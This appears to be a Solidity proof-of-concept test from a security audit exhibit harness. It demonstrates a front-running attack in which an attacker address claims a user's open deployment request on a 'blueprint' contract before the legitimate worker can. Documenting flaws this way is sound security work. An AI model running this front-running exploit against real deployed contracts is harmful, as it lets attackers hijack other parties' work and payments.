// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9_L00_r1 is ExhibitHarness {
    address internal constant USER = address(0xCAFE);
    address internal constant WORKER = address(0xB0B);
    address internal constant ATTACKER = address(0xA77AC);

    function _createOpenRequest(address user, bytes32 pid) private returns (bytes32 reqId) {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, "proposal", "server");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);

        _attacker(ATTACKER);
        _victim(WORKER);

        bytes32 pidA = keccak256("projectA");
        bytes32 pidB = keccak256("projectB");

        bytes32 reqA = _createOpenRequest(USER, pidA);
        bytes32 reqB = _createOpenRequest(USER, pidB);

        bytes memory dataA = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidA, reqA
        );
        vm.prank(WORKER);
        bool okBefore = _probe("workerAcceptDeployment", address(blueprint), dataA);
        assertTrue(okBefore, "legitimate worker could not accept open request");

        // Attacker front-runs the worker's pending transaction for request B.
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        bytes memory dataB = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pidB, reqB
        );
        vm.prank(WORKER);
        bool okAfter = _probe("workerAcceptDeployment", address(blueprint), dataB);
        assertFalse(okAfter, "worker accepted request despite attacker front-run");

        (, address deployWorker) = blueprint.requestDeploymentStatus(reqB);
        assertEq(deployWorker, ATTACKER, "attacker did not capture deployment request");
    }
}
